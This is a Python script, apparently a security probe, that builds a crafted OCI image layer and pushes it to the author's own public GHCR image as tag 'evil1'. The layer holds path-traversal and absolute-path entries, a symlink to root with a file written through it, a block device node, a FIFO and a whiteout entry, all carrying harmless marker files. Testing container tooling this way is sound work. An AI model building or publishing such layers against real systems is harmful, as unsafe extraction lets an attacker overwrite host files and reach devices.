"""Runs in GitHub Actions: push a hand-crafted raw OCI layer (traversal/symlink/device)
onto our own public GHCR image, tag evil1."""
import copy
import gzip
import hashlib
import io
import json
import os
import tarfile

import requests

TAG = 'OCI_EVIL_LAYER_7ab41f2d'
REPO = os.environ.get('GITHUB_REPOSITORY', 'obscuredeer/oci-layer-probe').lower()
ACTOR = os.environ.get('GITHUB_ACTOR', 'obscuredeer')
GH_TOKEN = os.environ['GH_TOKEN']


def make_tar():
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode='w', format=tarfile.PAX_FORMAT) as tf:
        def add(name, data=b'', typ=tarfile.REGTYPE, linkname='', mode=0o644, major=None, minor=None):
            ti = tarfile.TarInfo(name)
            ti.mtime = 0
            ti.uid = 0
            ti.gid = 0
            ti.mode = mode
            ti.type = typ
            if typ == tarfile.REGTYPE:
                ti.size = len(data)
                tf.addfile(ti, io.BytesIO(data))
            else:
                ti.linkname = linkname
                if major is not None:
                    ti.devmajor = major
                    ti.devminor = minor
                tf.addfile(ti)
        add('oci_evil_marker_%s.txt' % TAG, ('EVIL_MARKER_' + TAG + '\n').encode())
        add('oci_evil_abs_%s.txt' % TAG, b'ABS\n')
        add('/oci_evil_abs2_%s.txt' % TAG, b'ABS2\n')
        add('../../../../oci_evil_trav_%s.txt' % TAG, b'TRAV\n')
        add('usr/bin/../../../../etc/oci_evil_trav2_%s.txt' % TAG, b'TRAV2\n')
        add('oci_evil_sl', typ=tarfile.SYMTYPE, linkname='/', mode=0o777)
        add('oci_evil_sl/tmp/oci_evil_slchild_%s.txt' % TAG, b'SLCHILD\n')
        add('oci_evil_dev_sda', typ=tarfile.BLKTYPE, mode=0o666, major=8, minor=0)
        add('oci_evil_fifo', typ=tarfile.FIFOTYPE, mode=0o660)
        add('oci_evil_white', typ=tarfile.DIRTYPE, mode=0o755)
        add('oci_evil_white/.wh.victim', b'')
    return buf.getvalue()


def upload(sess, base, data):
    r = sess.post(base + '/blobs/uploads/', timeout=30)
    print('upload init', r.status_code, r.headers.get('location'))
    if r.status_code != 202:
        raise SystemExit('upload init failed: %s %s' % (r.status_code, r.text[:300]))
    loc = r.headers['location']
    if loc.startswith('/'):
        loc = 'https://ghcr.io' + loc
    r = sess.patch(loc, data=data, headers={'Content-Type': 'application/octet-stream'}, timeout=120)
    print('upload patch', r.status_code, r.headers.get('location'))
    loc2 = r.headers.get('location') or loc
    if loc2.startswith('/'):
        loc2 = 'https://ghcr.io' + loc2
    dg = 'sha256:' + hashlib.sha256(data).hexdigest()
    sep = '&' if '?' in loc2 else '?'
    r = sess.put(loc2 + sep + 'digest=' + dg, data=b'',
                 headers={'Content-Type': 'application/octet-stream'}, timeout=120)
    print('upload put', r.status_code, r.headers.get('docker-content-digest'), r.text[:200])
    if r.status_code not in (200, 201):
        raise SystemExit('upload put failed')
    return dg


def main():
    sess = requests.Session()
    tr = sess.get('https://ghcr.io/token',
                  params={'service': 'ghcr.io', 'scope': 'repository:%s:pull,push' % REPO},
                  auth=(ACTOR, GH_TOKEN), timeout=30)
    print('token', tr.status_code, tr.text[:100])
    tr.raise_for_status()
    tok = tr.json()['token']
    sess.headers.update({'Authorization': 'Bearer ' + tok})
    base = 'https://ghcr.io/v2/' + REPO
    accept = ('application/vnd.oci.image.index.v1+json, application/vnd.oci.image.manifest.v1+json, '
              'application/vnd.docker.distribution.manifest.v2+json')
    ix = sess.get(base + '/manifests/main', headers={'Accept': accept}, timeout=30)
    print('index', ix.status_code, ix.headers.get('content-type'))
    idx = ix.json()
    sel = [m for m in idx['manifests'] if (m.get('platform') or {}).get('architecture') == 'amd64'][0]
    print('selected', sel['digest'])
    man = sess.get(base + '/manifests/' + sel['digest'],
                   headers={'Accept': 'application/vnd.oci.image.manifest.v1+json'}, timeout=30).json()
    cfg_bytes = sess.get(base + '/blobs/' + man['config']['digest'], timeout=30).content
    cfg = json.loads(cfg_bytes)
    print('config keys', list(cfg), 'layers', len(man['layers']))

    tar_bytes = make_tar()
    gz = gzip.compress(tar_bytes, mtime=0)
    diff = 'sha256:' + hashlib.sha256(tar_bytes).hexdigest()
    print('tar', len(tar_bytes), 'gz', len(gz), 'diff', diff)
    layer_digest = upload(sess, base, gz)

    cfg['rootfs']['diff_ids'].append(diff)
    cfg.setdefault('history', []).append({'created': '2026-12-26T00:00:00Z',
                                           'created_by': 'evil handcrafted OCI layer'})
    newcfg = json.dumps(cfg, separators=(',', ':')).encode()
    cfg_digest = upload(sess, base, newcfg)

    nm = copy.deepcopy(man)
    nm['config'] = {'mediaType': man['config'].get('mediaType', 'application/vnd.oci.image.config.v1+json'),
                    'size': len(newcfg), 'digest': cfg_digest}
    nm['layers'].append({'mediaType': 'application/vnd.oci.image.layer.v1.tar+gzip',
                         'digest': layer_digest, 'size': len(gz)})
    r = sess.put(base + '/manifests/evil1', data=json.dumps(nm).encode(),
                 headers={'Content-Type': 'application/vnd.oci.image.manifest.v1+json'}, timeout=30)
    print('PUT evil1', r.status_code, r.text[:300])
    print('DONE')

if __name__ == '__main__':
    main()
